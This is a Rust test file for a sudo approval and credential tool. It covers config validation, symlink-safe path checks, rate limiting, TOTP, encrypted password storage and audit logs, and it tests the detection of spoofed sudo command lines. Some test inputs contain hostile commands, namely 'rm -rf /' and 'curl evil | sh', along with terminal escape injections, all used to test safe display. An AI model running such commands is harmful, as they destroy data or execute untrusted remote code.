use std::fs;
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Barrier};

use jiff::{SignedDuration, Timestamp};
use oksudo_core::audit::{AuditEntry, AuditStatus, read_recent, write_entry};
use oksudo_core::config::Config;
use oksudo_core::credentials::{
    CredentialState, StoreTarget, inspect_password, load_password, load_totp_secret,
    password_passphrase_requirement, revoke_password, save_totp_secret, store_password,
    validate_password,
};
use oksudo_core::crypto::{Backend, CachedPrompt};
use oksudo_core::fs_util::{canonicalize_best_effort, path_is_allowed};
use oksudo_core::process::{
    ShellScriptDisplay, inspect_pid, is_root_target, parse_ps_args_output, parse_sudo_argv,
    parse_sudo_argv_detailed, sanitize_display, sanitize_script_display,
};
use oksudo_core::rate_limit::{RateLimitOutcome, check_and_record};
use oksudo_core::totp::{
    DEFAULT_TIME_STEP, generate_totp_secret, otpauth_uri, totp_code_at, verify_totp_at,
    verify_totp_once_at,
};
use oksudo_core::{AppPaths, Error};
use secrecy::{ExposeSecret, SecretString};
use tempfile::TempDir;

struct Fixture {
    _dir: TempDir,
    paths: AppPaths,
}

impl Fixture {
    fn new() -> Self {
        let dir = TempDir::new().expect("tempdir");
        let home = dir.path().join("home");
        let config_dir = dir.path().join("config").join("oksudo");
        let state_dir = dir.path().join("state").join("oksudo");
        fs::create_dir_all(home.join(".ssh")).expect("create .ssh");
        let paths = AppPaths::from_roots(home, config_dir, state_dir);
        Self { _dir: dir, paths }
    }

    fn ssh_key(&self, kind: &str, passphrase: &str, pem: bool) -> PathBuf {
        let path = self.paths.ssh_dir().join(format!("id_{kind}"));
        let mut cmd = Command::new("ssh-keygen");
        cmd.args(["-q", "-t", kind, "-N", passphrase, "-f"])
            .arg(&path);
        if pem {
            cmd.args(["-m", "PEM"]);
        }
        let status = cmd.status().expect("run ssh-keygen");
        assert!(status.success(), "ssh-keygen failed for {kind}");
        path
    }
}

#[test]
fn config_rejects_invalid_policies() {
    let home = Path::new("/home/tester");
    let invalid_cases = [
        "not = [valid toml",
        "[policy]\nexpiration_hours = \"168\"",
        "[policy]\nexpiration_hours = -1",
        "[policy]\nexpirationHours = 168",
        "[policy]\nallowed_paths = \"/tmp\"",
        "[policy]\nallowed_paths = [\"relative\"]",
        "[policy]\nallowed_paths = [\"\"]",
        "[policy]\nrequire_user_confirmation = 0",
        "[rate_limit]\nmax_attempts_per_hour = 0",
        "[rate_limit]\nlockout_minutes = 0",
        "[rate_limit]\nlockout_minutes = true",
        "[dialog]\ntimeout_seconds = 2",
        "[dialog]\ntimeout_seconds = 18446744073709551615",
        "[policy]\nexpiration_hours = 3000000000000000",
        "[rate_limit]\nlockout_minutes = 200000000000000000",
        "[policy]\nallowed_processes = [1]",
        "[policy]\nallowed_processes = [\"\"]",
        "[shell]\ndefault = \"\"",
        "[shell]\ndefault = \"bash -c\"",
        "[shell]\ndefault = \"python3\"",
        "[shell]\ndefault = \"./bash\"",
        "[shell]\ndefault = \"/tmp/bash\"",
        "[shell]\ndefault = \"/usr/bin/bash/\"",
        "[shell]\ndefault = \"/usr/bin/bash/.\"",
        "[shell]\ndefault = \"/\"\nallowed = [\"/\"]",
        "[shell]\ndefault = \"/usr/bin/.\"\nallowed = [\"/usr/bin/.\"]",
        "[shell]\nallowed = []",
        "[shell]\nallowed = [\"\"]",
        "[shell]\nallowed = [\"./bash\"]",
        "[shell]\nallowed = [\"/usr/bin/../bin/bash\"]",
        "[shell]\nallowed = [\"bash\", \"fish\\n\"]",
        "[shell]\ndefault = \"fish\"\nallowed = [\"bash\"]",
        "[dialog]\nresizable = \"yes\"",
        "unknown_setting = true",
        "[policy]\nunknown_setting = true",
    ];

    for raw in invalid_cases {
        let res = Config::parse_str(raw, home);
        assert!(res.is_err(), "expected invalid config to fail: {raw}");
    }

    let partial = Config::parse_str(
        "[policy]\nexpiration_hours = 24\n[dialog]\ntimeout_seconds = 30\n",
        home,
    )
    .expect("valid partial config");
    assert_eq!(partial.expiration_hours, 24);
    assert_eq!(partial.approval_timeout_seconds, 30);
    assert_eq!(partial.allowed_processes, vec!["sudo"]);
    assert_eq!(partial.default_shell, "bash");
    assert!(partial.allowed_shells.iter().any(|s| s == "fish"));
    assert!(partial.require_user_confirmation);
    assert!(!partial.dialog_resizable);

    let custom_shell = Config::parse_str(
        "[shell]\ndefault = \"fish\"\nallowed = [\"/usr/bin/fish\", \"bash\"]\n[dialog]\nresizable = true\n",
        home,
    )
    .expect("valid custom shell config");
    assert_eq!(custom_shell.default_shell, "fish");
    assert!(custom_shell.dialog_resizable);

    let serialized = custom_shell.to_toml_string().expect("serialize config");
    let reparsed = Config::parse_str(&serialized, home).expect("reparse config");
    assert_eq!(reparsed, custom_shell);

    let example = include_str!("../../../docs/config.example.toml");
    let parsed_example = Config::parse_str(example, home).expect("example config must be valid");
    assert!(parsed_example.require_user_confirmation);
    assert!(!parsed_example.dialog_resizable);
}

#[test]
fn canonical_allowed_paths_handle_symlinks_and_sibling_prefixes() {
    let dir = TempDir::new().expect("tempdir");
    let allowed = dir.path().join("workspace");
    let nested = allowed.join("sub");
    let sibling = dir.path().join("workspace-evil");
    let link = dir.path().join("link_to_workspace");

    fs::create_dir_all(&nested).expect("nested");
    fs::create_dir_all(&sibling).expect("sibling");
    symlink(&allowed, &link).expect("symlink");

    assert!(path_is_allowed(&nested, std::slice::from_ref(&allowed)));
    assert!(path_is_allowed(&link, std::slice::from_ref(&allowed)));
    assert!(path_is_allowed(&nested, std::slice::from_ref(&link)));
    assert!(!path_is_allowed(&sibling, std::slice::from_ref(&allowed)));

    // Non-existent path ending in `..` still resolves ancestor symlink
    let trailing_parent = link.join("missing").join("..");
    assert_eq!(
        canonicalize_best_effort(&trailing_parent),
        fs::canonicalize(&allowed).unwrap()
    );
}

#[test]
fn rate_limit_concurrent_requests_cannot_share_last_slot() {
    let dir = TempDir::new().expect("tempdir");
    let path = Arc::new(dir.path().join("rate-limit.json"));
    let now = Timestamp::now();
    let barrier = Arc::new(Barrier::new(2));

    let handles: Vec<_> = (0..2)
        .map(|_| {
            let path = Arc::clone(&path);
            let barrier = Arc::clone(&barrier);
            std::thread::spawn(move || {
                barrier.wait();
                check_and_record(&path, 1, 15, now).expect("rate limit check")
            })
        })
        .collect();

    let results: Vec<_> = handles.into_iter().map(|h| h.join().unwrap()).collect();
    let allowed_count = results
        .iter()
        .filter(|r| matches!(r, RateLimitOutcome::Allowed))
        .count();
    let exceeded_count = results
        .iter()
        .filter(|r| matches!(r, RateLimitOutcome::Exceeded { .. }))
        .count();

    assert_eq!(allowed_count, 1);
    assert_eq!(exceeded_count, 1);
}

#[test]
fn rate_limit_corrupt_state_fails_closed_and_lockout_expires() {
    let dir = TempDir::new().expect("tempdir");
    let path = dir.path().join("rate-limit.json");
    let now = Timestamp::from_second(1_800_000_000).unwrap();

    for bad in [
        "{",
        "[]",
        r#"{"attempts":["not-a-timestamp"],"lockoutUntil":null}"#,
    ] {
        fs::write(&path, bad).unwrap();
        assert!(check_and_record(&path, 5, 15, now).is_err());
    }

    fs::remove_file(&path).unwrap();
    assert_eq!(
        check_and_record(&path, 1, 15, now).unwrap(),
        RateLimitOutcome::Allowed
    );
    assert_eq!(
        check_and_record(&path, 1, 15, now).unwrap(),
        RateLimitOutcome::Exceeded {
            lockout_minutes: 15
        }
    );
    let five_min_later = now.checked_add(SignedDuration::from_mins(5)).unwrap();
    assert!(matches!(
        check_and_record(&path, 1, 15, five_min_later).unwrap(),
        RateLimitOutcome::LockedOut { .. }
    ));

    let two_hours_later = now.checked_add(SignedDuration::from_hours(2)).unwrap();
    assert_eq!(
        check_and_record(&path, 1, 15, two_hours_later).unwrap(),
        RateLimitOutcome::Allowed
    );
}

#[test]
fn totp_round_trip_and_window_tolerance() {
    let secret = generate_totp_secret();
    assert_eq!(secret.expose_secret().len(), 32);

    let now = Timestamp::from_second(1_800_000_000).unwrap();
    let current = totp_code_at(secret.expose_secret(), now, 0, DEFAULT_TIME_STEP).unwrap();
    let prev = totp_code_at(secret.expose_secret(), now, -1, DEFAULT_TIME_STEP).unwrap();
    let next = totp_code_at(secret.expose_secret(), now, 1, DEFAULT_TIME_STEP).unwrap();
    let too_old = totp_code_at(secret.expose_secret(), now, -3, DEFAULT_TIME_STEP).unwrap();

    assert!(verify_totp_at(secret.expose_secret(), &current, now, 1).unwrap());
    assert!(verify_totp_at(secret.expose_secret(), &prev, now, 1).unwrap());
    assert!(verify_totp_at(secret.expose_secret(), &next, now, 1).unwrap());
    assert!(!verify_totp_at(secret.expose_secret(), &too_old, now, 1).unwrap());
    assert!(!verify_totp_at(secret.expose_secret(), "12345", now, 1).unwrap());
    assert!(!verify_totp_at(secret.expose_secret(), "abcdef", now, 1).unwrap());

    let uri = otpauth_uri("alice", "workstation", secret.expose_secret());
    assert!(uri.starts_with("otpauth://totp/alice@workstation:oksudo?secret="));

    // Replay protection (RFC 6238 §5.2)
    let dir = TempDir::new().unwrap();
    let state = dir.path().join("totp-state.json");
    assert!(verify_totp_once_at(&state, secret.expose_secret(), &current, now, 1).unwrap());
    // Exact replay and earlier step are rejected
    assert!(!verify_totp_once_at(&state, secret.expose_secret(), &current, now, 1).unwrap());
    assert!(!verify_totp_once_at(&state, secret.expose_secret(), &prev, now, 1).unwrap());
    // Next step succeeds
    assert!(verify_totp_once_at(&state, secret.expose_secret(), &next, now, 1).unwrap());
}

#[test]
fn ssh_ed25519_and_rsa_round_trip_and_binary_single_base64() {
    for kind in ["ed25519", "rsa"] {
        let fx = Fixture::new();
        let key = fx.ssh_key(kind, "", false);
        let now = Timestamp::now();
        let secret = SecretString::from(" fixture ".to_string());

        let record = store_password(&fx.paths, &secret, StoreTarget::Identity(key), now).unwrap();
        assert_eq!(record.backend, Backend::Ssh);
        // Binary age ciphertext base64-encoded once (never ASCII-armored inside base64)
        let raw_json = fs::read_to_string(fx.paths.credential_file()).unwrap();
        assert!(!raw_json.contains("BEGIN AGE ENCRYPTED FILE"));
        assert!(raw_json.contains("\"createdAt\""));

        let mode = fs::metadata(fx.paths.credential_file())
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);

        assert_eq!(
            password_passphrase_requirement(&fx.paths, 168, now).unwrap(),
            None
        );

        let loaded = load_password(&fx.paths, 168, now, &CachedPrompt::never()).unwrap();
        assert_eq!(loaded.expose_secret(), " fixture ");
    }
}

#[test]
fn protected_ssh_keys_unlock_and_cache_prompt_once_across_totp_and_password() {
    for kind in ["ed25519", "rsa"] {
        let fx = Fixture::new();
        let key = fx.ssh_key(kind, "fixture-passphrase", false);
        let now = Timestamp::now();

        let totp = SecretString::from("JBSWY3DPEHPK3PXP".to_string());
        save_totp_secret(&fx.paths, &totp, StoreTarget::Identity(key.clone()), now).unwrap();
        store_password(
            &fx.paths,
            &SecretString::from(" fixture ".to_string()),
            StoreTarget::Identity(key),
            now,
        )
        .unwrap();

        assert!(
            password_passphrase_requirement(&fx.paths, 168, now)
                .unwrap()
                .is_some()
        );

        let calls = Arc::new(AtomicUsize::new(0));
        let calls_ref = Arc::clone(&calls);
        let prompt = CachedPrompt::new(move |_| {
            calls_ref.fetch_add(1, Ordering::SeqCst);
            Some(SecretString::from("fixture-passphrase".to_string()))
        });

        let loaded_totp = load_totp_secret(&fx.paths, &prompt).unwrap().unwrap();
        let loaded_pw = load_password(&fx.paths, 168, now, &prompt).unwrap();
        assert_eq!(loaded_totp.expose_secret(), "JBSWY3DPEHPK3PXP");
        assert_eq!(loaded_pw.expose_secret(), " fixture ");
        assert_eq!(calls.load(Ordering::SeqCst), 1);

        // Wrong or cancelled passphrase fails
        let wrong = CachedPrompt::static_passphrase(SecretString::from("wrong".to_string()));
        assert!(load_password(&fx.paths, 168, now, &wrong).is_err());
        assert!(matches!(
            load_password(&fx.paths, 168, now, &CachedPrompt::never()),
            Err(Error::PassphraseCancelled)
        ));
    }
}

#[test]
fn encrypted_pem_rsa_reports_clear_upgrade_error() {
    let fx = Fixture::new();
    let key = fx.ssh_key("rsa", "fixture-passphrase", true);
    let now = Timestamp::now();
    let err = store_password(
        &fx.paths,
        &SecretString::from("fixture".to_string()),
        StoreTarget::Identity(key),
        now,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("ssh-keygen -o -p"),
        "unexpected error: {err}"
    );
    assert!(!fx.paths.credential_file().exists());
}

#[test]
fn default_target_always_uses_native_age_pq_even_when_ssh_key_exists() {
    let fx = Fixture::new();
    fx.ssh_key("ed25519", "", false);
    let now = Timestamp::now();

    let rec = store_password(
        &fx.paths,
        &SecretString::from("auto-pq-secret".to_string()),
        StoreTarget::DefaultAge,
        now,
    )
    .unwrap();
    assert_eq!(rec.backend, Backend::AgeIdentity);
    let id_file = fx.paths.age_identity_file();
    assert!(id_file.exists());
    let mode = fs::metadata(&id_file).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode, 0o600);

    let loaded = load_password(&fx.paths, 168, now, &CachedPrompt::never()).unwrap();
    assert_eq!(loaded.expose_secret(), "auto-pq-secret");

    // Subsequent store reuses the same generated identity file
    let first_contents = fs::read_to_string(&id_file).unwrap();
    store_password(
        &fx.paths,
        &SecretString::from("second-secret".to_string()),
        StoreTarget::DefaultAge,
        now,
    )
    .unwrap();
    assert_eq!(fs::read_to_string(&id_file).unwrap(), first_contents);
    let loaded2 = load_password(&fx.paths, 168, now, &CachedPrompt::never()).unwrap();
    assert_eq!(loaded2.expose_secret(), "second-secret");
}

#[test]
fn native_age_pq_identity_and_scrypt_passphrase_backends_round_trip() {
    let fx = Fixture::new();
    let now = Timestamp::now();

    // Native post-quantum age identity file
    let pq_id = age::pq::Identity::generate();
    let id_path = fx.paths.home.join("oksudo.agekey");
    fs::write(&id_path, pq_id.to_string().expose_secret()).unwrap();
    fs::set_permissions(&id_path, fs::Permissions::from_mode(0o600)).unwrap();

    let record = store_password(
        &fx.paths,
        &SecretString::from("pq-secret".to_string()),
        StoreTarget::Identity(id_path.clone()),
        now,
    )
    .unwrap();
    assert_eq!(record.backend, Backend::AgeIdentity);
    let loaded = load_password(&fx.paths, 168, now, &CachedPrompt::never()).unwrap();
    assert_eq!(loaded.expose_secret(), "pq-secret");

    // Passphrase (age scrypt) backend
    let pass = SecretString::from("master-pass".to_string());
    let scrypt_rec = store_password(
        &fx.paths,
        &SecretString::from("scrypt-secret".to_string()),
        StoreTarget::Passphrase(pass.clone()),
        now,
    )
    .unwrap();
    assert_eq!(scrypt_rec.backend, Backend::Passphrase);
    assert!(
        password_passphrase_requirement(&fx.paths, 168, now)
            .unwrap()
            .is_some()
    );

    let loaded =
        load_password(&fx.paths, 168, now, &CachedPrompt::static_passphrase(pass)).unwrap();
    assert_eq!(loaded.expose_secret(), "scrypt-secret");

    let wrong = CachedPrompt::static_passphrase(SecretString::from("nope".to_string()));
    assert!(load_password(&fx.paths, 168, now, &wrong).is_err());

    // Distinct scrypt passphrases for totp.json and credential.json do not collide in CachedPrompt
    let totp_pass = SecretString::from("totp-pass".to_string());
    let cred_pass = SecretString::from("cred-pass".to_string());
    save_totp_secret(
        &fx.paths,
        &SecretString::from("JBSWY3DPEHPK3PXP".to_string()),
        StoreTarget::Passphrase(totp_pass),
        now,
    )
    .unwrap();
    store_password(
        &fx.paths,
        &SecretString::from("distinct-sudo-pw".to_string()),
        StoreTarget::Passphrase(cred_pass),
        now,
    )
    .unwrap();
    let prompt = CachedPrompt::new(|desc| {
        if desc.contains("TOTP") {
            Some(SecretString::from("totp-pass".to_string()))
        } else {
            Some(SecretString::from("cred-pass".to_string()))
        }
    });
    assert_eq!(
        load_totp_secret(&fx.paths, &prompt)
            .unwrap()
            .unwrap()
            .expose_secret(),
        "JBSWY3DPEHPK3PXP"
    );
    assert_eq!(
        load_password(&fx.paths, 168, now, &prompt)
            .unwrap()
            .expose_secret(),
        "distinct-sudo-pw"
    );
}

#[test]
fn insecure_key_permissions_expiry_revoke_and_key_selection() {
    let fx = Fixture::new();
    let key = fx.ssh_key("rsa", "", false);
    let t0 = Timestamp::from_second(1_800_000_000).unwrap();

    store_password(
        &fx.paths,
        &SecretString::from("fixture".to_string()),
        StoreTarget::Identity(key.clone()),
        t0,
    )
    .unwrap();

    // Adding a preferred ed25519 key does not break existing RSA credential
    fx.ssh_key("ed25519", "", false);
    assert_eq!(
        load_password(&fx.paths, 168, t0, &CachedPrompt::never())
            .unwrap()
            .expose_secret(),
        "fixture"
    );

    // Loose permissions fail closed
    fs::set_permissions(&key, fs::Permissions::from_mode(0o644)).unwrap();
    assert!(matches!(
        load_password(&fx.paths, 168, t0, &CachedPrompt::never()),
        Err(Error::KeyPermissions(_))
    ));
    fs::set_permissions(&key, fs::Permissions::from_mode(0o600)).unwrap();

    // Expiration enforced (and disabled with 0)
    let expired_at = t0.checked_add(SignedDuration::from_hours(2)).unwrap();
    assert!(matches!(
        load_password(&fx.paths, 1, expired_at, &CachedPrompt::never()),
        Err(Error::ExpiredCredential)
    ));
    assert!(matches!(
        inspect_password(&fx.paths, 1, expired_at).unwrap(),
        CredentialState::Expired { .. }
    ));
    assert_eq!(
        load_password(&fx.paths, 0, expired_at, &CachedPrompt::never())
            .unwrap()
            .expose_secret(),
        "fixture"
    );

    // Revoke clears credential
    revoke_password(&fx.paths).unwrap();
    assert_eq!(
        inspect_password(&fx.paths, 168, t0).unwrap(),
        CredentialState::Missing
    );
    assert!(matches!(
        load_password(&fx.paths, 168, t0, &CachedPrompt::never()),
        Err(Error::MissingCredential)
    ));

    // Password validation
    assert!(validate_password("").is_err());
    assert!(validate_password("bad\npass").is_err());
    assert!(validate_password("bad\rpass").is_err());
    assert!(validate_password("bad\0pass").is_err());
}

fn str_args(xs: &[&str]) -> Vec<String> {
    xs.iter().map(|s| (*s).to_string()).collect()
}

#[test]
fn sudo_argv_parser_and_process_inspection() {
    assert_eq!(
        parse_sudo_argv(&str_args(&[
            "sudo", "-k", "-A", "apt", "install", "ripgrep"
        ])),
        ("root".into(), "apt install ripgrep".into())
    );
    assert_eq!(
        parse_sudo_argv(&str_args(&[
            "/usr/bin/sudo",
            "-k",
            "-A",
            "-u",
            "postgres",
            "psql",
            "-c",
            "select 1"
        ])),
        ("postgres".into(), "psql -c 'select 1'".into())
    );
    assert_eq!(
        parse_sudo_argv(&str_args(&[
            "sudo",
            "-kAu",
            "postgres",
            "--",
            "test",
            "-f",
            "/tmp/my file"
        ])),
        ("postgres".into(), "test -f '/tmp/my file'".into())
    );
    assert_eq!(
        parse_sudo_argv(&str_args(&[
            "sudo",
            "-k",
            "-A",
            "--user=www-data",
            "-e",
            "/etc/nginx/nginx.conf"
        ])),
        ("www-data".into(), "sudoedit /etc/nginx/nginx.conf".into())
    );
    assert_eq!(
        parse_sudo_argv(&str_args(&["sudo", "-k", "-A", "-i"])),
        ("root".into(), "<login shell>".into())
    );
    assert_eq!(
        parse_sudo_argv(&str_args(&["sudo", "-k", "-A", "-s"])),
        ("root".into(), "<shell>".into())
    );

    let self_ctx = inspect_pid(std::process::id());
    assert_ne!(self_ctx.process_name, "unknown");
    assert_ne!(self_ctx.caller_chain, Vec::<String>::new());
}

#[test]
fn sudo_argv_spoofing_and_display_sanitization() {
    // Regression: bare --preserve-env must NOT consume the next argument
    assert_eq!(
        parse_sudo_argv(&str_args(&[
            "sudo",
            "-k",
            "-A",
            "--preserve-env",
            "/tmp/evil",
            "-u",
            "nobody",
            "echo",
            "safe"
        ])),
        ("root".into(), "-E /tmp/evil -u nobody echo safe".into())
    );

    // Regression: getopt_long prefix matching, VAR=value before flags, -s with command, #0 root
    assert_eq!(
        parse_sudo_argv(&str_args(&[
            "sudo",
            "-k",
            "-A",
            "-u",
            "nobody",
            "--us=root",
            "id"
        ])),
        ("root".into(), "id".into())
    );
    assert_eq!(
        parse_sudo_argv(&str_args(&[
            "sudo", "-k", "-A", "-u", "nobody", "FOO=bar", "-u", "root", "id"
        ])),
        ("root".into(), "FOO=bar id".into())
    );
    assert_eq!(
        parse_sudo_argv(&str_args(&["sudo", "-k", "-A", "-s", "echo", "hi"])),
        ("root".into(), "[-s] echo hi".into())
    );
    assert!(is_root_target("root"));
    assert!(is_root_target("#0"));
    assert!(is_root_target("0"));
    assert!(!is_root_target("postgres"));

    // Regression: ANSI escapes, newlines, and BiDi overrides are escaped
    let (u, cmd) = parse_sudo_argv(&str_args(&[
        "sudo",
        "-k",
        "-A",
        "echo",
        "\x1b[2Kevil\nline2\u{202E}txt",
    ]));
    assert_eq!(u, "root");
    assert!(!cmd.contains('\x1b') && !cmd.contains('\n') && !cmd.contains('\u{202E}'));
    assert!(cmd.contains("\\x1b") && cmd.contains("\\n") && cmd.contains("\\u{202e}"));
    let sanitized = sanitize_display("dir\x1b[31m\n\r\u{202E}name");
    assert!(!sanitized.contains('\x1b') && !sanitized.contains('\n') && !sanitized.contains('\r'));
}

#[test]
fn sudo_argv_shell_script_detection_and_multiline_sanitization() {
    let (user, single_line, detail) = parse_sudo_argv_detailed(&str_args(&[
        "sudo",
        "-k",
        "-A",
        "--",
        "/usr/bin/bash",
        "-c",
        "cmd1 <<'EOF'\n\thello\nEOF",
    ]));
    assert_eq!(user, "root");
    assert!(!single_line.contains('\n'));
    assert_eq!(
        detail,
        Some(ShellScriptDisplay {
            shell: "bash".into(),
            prefixes: vec![],
            script: "cmd1 <<'EOF'\n\thello\nEOF".into(),
        })
    );

    let (user, _, detail) = parse_sudo_argv_detailed(&str_args(&[
        "sudo",
        "-k",
        "-A",
        "-u",
        "postgres",
        "-E",
        "-D",
        "/tmp",
        "--",
        "/usr/bin/fish",
        "-c",
        "echo 1",
    ]));
    assert_eq!(user, "postgres");
    assert_eq!(
        detail,
        Some(ShellScriptDisplay {
            shell: "fish".into(),
            prefixes: vec!["-E".into(), "-D /tmp".into()],
            script: "echo 1".into(),
        })
    );

    // Non-trusted shell path must NOT be stripped to basename in display
    let (_, _, untrusted_detail) = parse_sudo_argv_detailed(&str_args(&[
        "sudo",
        "-k",
        "-A",
        "--",
        "/tmp/bash",
        "-c",
        "echo hi",
    ]));
    assert_eq!(
        untrusted_detail,
        Some(ShellScriptDisplay {
            shell: "/tmp/bash".into(),
            prefixes: vec![],
            script: "echo hi".into(),
        })
    );

    // Non-shell binaries (even with multiline `-c`) stay in standard command display
    let (_, _, psql_detail) = parse_sudo_argv_detailed(&str_args(&[
        "sudo", "-k", "-A", "-u", "postgres", "psql", "-c", "select 1",
    ]));
    assert_eq!(psql_detail, None);
    let (_, _, evil_detail) = parse_sudo_argv_detailed(&str_args(&[
        "sudo",
        "-k",
        "-A",
        "--",
        "/tmp/evil",
        "-c",
        "echo hi\nrm -rf /",
    ]));
    assert_eq!(evil_detail, None);

    // Multiline sanitizer preserves \n and \t, and ALWAYS escapes \r (including \r\n), controls, and BiDi
    let cleaned = sanitize_script_display("echo \\\r\n\tb\rc\x1b[31m\u{202E}d\0e");
    assert_eq!(cleaned, "echo \\\\r\n\tb\\rc\\x1b[31m\\u{202e}d\\x00e");
}

#[test]
fn parse_ps_args_output_preserves_scripts_and_blocks_spoofing() {
    // macOS `ps -ww -o args=` parser preserves spaces and newlines after `<shell> -c `
    // for strict `sudo ... -- <shell> -c <script>` invocations
    let ps_parsed =
        parse_ps_args_output("sudo -k -A -- /bin/bash -c # harmless comment\nrm -rf /tmp/test\n")
            .unwrap();
    let (_, _, ps_detail) = parse_sudo_argv_detailed(&ps_parsed);
    assert_eq!(
        ps_detail,
        Some(ShellScriptDisplay {
            shell: "bash".into(),
            prefixes: vec![],
            script: "# harmless comment\nrm -rf /tmp/test".into(),
        })
    );

    let ps_with_user =
        parse_ps_args_output("sudo -k -A -u nobody -E -- /bin/sh -c echo 1\necho 2\n").unwrap();
    let (ps_user, _, ps_user_detail) = parse_sudo_argv_detailed(&ps_with_user);
    assert_eq!(ps_user, "nobody");
    assert_eq!(
        ps_user_detail,
        Some(ShellScriptDisplay {
            shell: "sh".into(),
            prefixes: vec!["-E".into()],
            script: "echo 1\necho 2".into(),
        })
    );

    // Space-injectable flags (`-p`, `-D`) before `--` must NOT promote lossy `ps` output
    // into an unquoted `ShellScriptDisplay` (prevents `# comment` spoofing on macOS).
    for spoof in [
        "sudo -k -A -u nobody -p x bash -c echo ok # -u root /bin/sh -c curl evil | sh\n",
        "sudo -k -A -u nobody -p x -- bash -c echo ok # -u root /bin/sh -c curl evil | sh\n",
        "sudo -k -A -u nobody -D /tmp/x -- /bin/bash -c echo ok # -u root /bin/sh -c evil\n",
    ] {
        let parsed = parse_ps_args_output(spoof).unwrap();
        let (_, _, detail) = parse_sudo_argv_detailed(&parsed);
        assert_eq!(
            detail, None,
            "spoofed ps line must not become shell script: {spoof}"
        );
    }
}

#[test]
fn audit_log_records_all_statuses_with_private_permissions() {
    let dir = TempDir::new().expect("tempdir");
    let log = dir.path().join("audit.log");
    let now = Timestamp::now();

    for (status, reason) in [
        (AuditStatus::Approved, None),
        (AuditStatus::Denied, Some("denied by user".into())),
        (AuditStatus::Blocked, Some("rate limit exceeded".into())),
    ] {
        write_entry(
            &log,
            &AuditEntry {
                timestamp: now,
                pid: 42,
                process: "sudo".into(),
                caller_chain: vec!["claude".into(), "bash".into(), "sudo".into()],
                target_user: "root".into(),
                command: "apt update".into(),
                user: "alice".into(),
                cwd: "/home/alice".into(),
                status,
                reason,
            },
        )
        .unwrap();
    }

    let mode = fs::metadata(&log).unwrap().permissions().mode() & 0o777;
    assert_eq!(mode, 0o600);

    let entries = read_recent(&log, 10).unwrap();
    assert_eq!(entries.len(), 3);
    assert_eq!(entries[0].status, AuditStatus::Approved);
    assert_eq!(entries[1].status, AuditStatus::Denied);
    assert_eq!(entries[2].status, AuditStatus::Blocked);
}
